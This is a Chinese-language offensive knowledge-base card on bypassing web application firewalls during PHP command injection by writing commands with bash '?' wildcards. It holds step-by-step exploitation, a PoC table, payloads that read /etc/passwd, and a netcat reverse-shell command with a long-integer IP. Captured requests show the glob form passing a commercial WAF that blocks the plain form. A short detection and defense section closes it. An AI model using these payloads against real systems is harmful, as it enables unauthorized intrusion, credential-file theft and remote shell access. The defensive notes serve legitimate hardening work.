---
id: web-php-rce-bash-wildcard-glob-command-path-waf-bypass-long-ip-reverse-shell
title: WAF 下命令注入用 bash 通配符 ? 打散命令与路径：/???/??t /???/??ss?? 读 passwd、/???/?c.??????????? -e /???/b??h 2130706433 1337 反弹 shell（长整型 IP 去掉点）、echo /*/*ss* 枚举；用 ? 不用 *
type: scenario
domain: web
path: web/php/rce
technique: bash-wildcard-question-glob-command-path-waf-bypass
tags:
- php
- rce
- command-injection
- waf-bypass
- glob
- wildcard
- linux
- bash
- reverse-shell
- ip-obfuscation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1434
  verified_at: '2026-12-20T18:14:38+08:00'
  notes: 已对照原文与配图 01-10 核对：/???/??t /???/??ss??（图01/03）、/???/?s → /bin/ls（图02）、/???/?c.??????????? -e /???/b??h 2130706433 1337（原文含 nc 无 -e 需 nc.traditional 说明，图04）、echo /*/*ss*（图05）、? 与 * 取舍、长整型 IP 2130706433=127.0.0.1、Sucuri WAF 403→通配符 200（图07）均一致；测试站点真实域名在卡内以 <host> 占位未出现；未复测
url: /docs/web/php/rce/web-php-rce-bash-wildcard-glob-command-path-waf-bypass-long-ip-reverse-shell/
draft: false
kb_aliases:
- /???/??t /???/??ss??
- /???/?s
- 问号通配符绕过 WAF
- 通配符绕过命令注入规则
- 2130706433 长整型 IP
- nc.traditional 通配符反弹 shell
- echo /*/*ss* 枚举
- Sucuri WAF 通配符绕过
---

## 一句话结论

当 WAF 用规则匹配命令注入里的字面量（`cat`、`/etc/passwd`、`/bin/` 等）时，可以只用 bash 通配符 `?` 改写命令与参数：`/???/??t /???/??ss??` 经 shell 展开后执行 `/bin/cat /etc/passwd`（伴生 `/dev/net`、`/etc/apt` 等目录报错），`/???/?s` 即 `/bin/ls`，`/???/?c.??????????? -e /???/b??h 2130706433 1337` 即 `nc.traditional -e /bin/bash 127.0.0.1 1337` 反弹 shell（`2130706433` 是 `127.0.0.1` 的长整型写法，避开点号）；WAF 看到的请求中没有任何敏感字面量，glob 是 shell 在执行期才展开的，因此 Sucuri WAF 拦下的 `cat /etc/passwd` 在换成通配符后被放行并执行；`echo /*/*ss*` 还能在 RCE 内枚举目标文件。

## 原理

- **两层解析的差异**：WAF 在 HTTP 层对参数值做字面/正则匹配（如“OS File Access Attempt”：`cat` + `/etc/passwd`），而执行侧是 `system($_GET['c'])` → `/bin/sh -c "<payload>"`；shell 在词法/路径展开阶段才把 glob（`?`、`*`、`[...]`）展开成真实路径。过滤器看到的是含 `?` 的字符串，shell 执行的是真实命令。
- **`?` 通配符匹配任意单个字符**：`/???/??t` 匹配「3 字符目录 + 以 t 结尾的 2 字符名」→ `/bin/cat`、`/dev/net`、`/etc/apt`、`/etc/opt` 等；shell 展开后按字母序第一个 `/bin/cat` 作为命令，其余匹配项成为它的参数，于是输出里有 `/bin/cat: /dev/net: Is a directory` 这类报错，但 `cat` 仍会读取后面的 `/etc/passwd`（`/???/??ss??` 命中 `passwd`，6 字符 `??ss??`）。只用字符长度信息即可拼出命令，不必知道具体字母。
- **为什么用 `?` 而不是 `*`**：`*` 在 SQL 注释 `/* … */` 里常见，很多 WAF 直接封 `*`（如防 `UNION SELECT 1,2,3 /*`）；`?` 通常不在黑名单里。
- **反弹 shell 写法**：`nc` 需 `-e` 才执行程序（Kali 的 `nc` 是 OpenBSD 版没有 `-e`，要用 `nc.traditional`），`nc.traditional` 用 `/???/?c.???????????` 匹配（`/bin/` 下 `?c.` + 11 个 `?`，即 `nc.traditional`）；`/bin/bash` 写成 `/???/b??h`；目标 IP `127.0.0.1` 写成 32 位整数 `2130706433`，避免 `.` 与 IP 字面量被规则命中，`nc` 能直接解析这种写法。攻击机 `nc -vlnp 1337` 监听。
- **枚举**：`echo /*/*ss*` 让 shell 把匹配到的路径（`/etc/passwd`、`/etc/ssh`、`/bin/less`、`/tmp/ssh-*` 等）整批打印，用于在 RCE 内摸清目录与文件名，再按 `?` 风格构造读文件命令。
- **局限与边界**：通配符会命中多个路径，命令名位置必须保证目标程序排序第一（否则执行的是别的程序）；目录匹配只报错不中断；需要目标为 bash/POSIX shell 且命令存在；若 WAF 拦截 `?` 或对“重复非字符”告警（OWASP CRS PL3）或做字符集白名单（PL4），此手法失效——PL3 下可把问号压到 3 个（`/?in/cat /et?/passw?`，见关联卡）。

## 触发条件

- 存在命令注入 sink 且由 shell 执行（原文靶页为 `system($_GET['c'])`），能观察到回显。
- WAF 按字面量/正则匹配命令与路径，且不拦 `?`（或允许少量 `?`）；原文在 Sucuri WAF 与 ModSecurity OWASP CRS 的 PL1/PL2 上实测放行。
- 目标为 Linux/bash 兼容 shell，`cat`/`ls`/`nc` 等命令存在且其路径可由 `?` 匹配。

## 利用步骤

1. 确认注入点与回显（如 `?c=echo+test`）。
2. 用 `/???/?s --help` 之类通配符形式验证 `?` 未被拦截、可执行命令。
3. 读文件：`/???/??t /???/??ss??`（=`/bin/cat /etc/passwd`）。
4. 枚举：`echo /*/*ss*` 列出匹配路径，确定下一步目标文件名。
5. 反弹 shell：攻击机 `nc -vlnp 1337`，目标发 `/???/?c.??????????? -e /???/b??h 2130706433 1337`。
6. 若被“重复非字符”规则拦，减少问号数量（`/?in/cat /et?/passw?`）。

## PoC

原文对照表：

```text
标准: /bin/nc 127.0.0.1 1337   → bypass: /???/n? 2130706433 1337        (字符集 / ? n 0-9)
标准: /bin/cat /etc/passwd     → bypass: /???/??t /???/??ss??          (字符集 / ? t s)
```

本地验证（原文图 01–05）：

```bash
/???/??t /???/??ss??                              # /bin/cat: /dev/net: Is a directory ... root:x:0:0:root:/root:/bin/bash ...
/???/?s --help                                    # Usage: /bin/ls [OPTION]... [FILE]...
echo /*/*ss*                                      # 列出 /etc/passwd、/etc/ssh、/bin/less、/tmp/ssh-* 等
/???/?c.??????????? -e /???/b??h 2130706433 1337  # Kali 上 nc.traditional -e /bin/bash 127.0.0.1 1337 反弹
```

WAF 实测（原文图 06/07，<host> 为测试站点）：

```text
http 'http://<host>/?c=/bin/cat+/etc/passwd'      → 403 Forbidden（Sucuri WebSite Firewall - Access Denied）
http 'http://<host>/?c=/???/??t+/???/??ss??'      → 200 OK，输出 passwd
http 'http://<host>/?c=echo+/???/??ss??'          → 200 OK，输出 /etc/passwd
```

## 变体与关联

- 既有同主题卡：[[web-php-rce-command-string-path-literal-filter-split-normalize-bypass]]（字面量过滤绕过：Tab、数组展开、多余首参数、路径归一化、`/et?/pa??wd` 通配符）、[[web-php-rce-command-name-blacklist-equivalent-rewrites]]（命令名黑名单：拼接/引号/编码/`/???/???/?at` 通配符/替代命令）。
- 本文章的 CRS 分级测试：[[web-php-rce-owasp-crs-paranoia-level-rce-payload-bypass-pl3-minimal-wildcard]]。
- 变体：`*` 通配（未被封时）、`[a-c]` 字符集、bash 花括号；Windows 无 VFS 通配，可改用环境变量子串/短文件名（另见既有卡）。
- 变体：反弹 shell 的二进制视目标而定（`perl`/`python`/`socat` 的路径同样可用 `?` 匹配）；长整型 IP 也可用 `0` 表示本机。

## 检测与防御

- **根因**：禁止拼接 shell 命令；用 `escapeshellarg`/`escapeshellcmd` 或 `proc_open` 数组形式调用；限制可执行命令白名单。
- **WAF**：不要只做字面量黑名单；启用字符集白名单/元字符异常检测（如 CRS 的 920272/920273 与“重复非字符”规则）；对 URL 解码后的参数统一归一化再匹配；对 `?`、`*`、`[` 等 glob 结构做分级拦截（注意避免误伤正常查询串）。
- **检测特征**：参数值中出现以 `/???/` 开头的路径、由纯 `?` 组成的路径段、`/*/*` 形式 glob、10 位十进制整数 IP（如 `2130706433`）、`/???/??` 形态命令名；对 `system`/`exec` 类函数入参与进程树做日志。
- **纵深防御**：容器内最小权限、限制出站连接（阻断反弹 shell）、出网白名单。
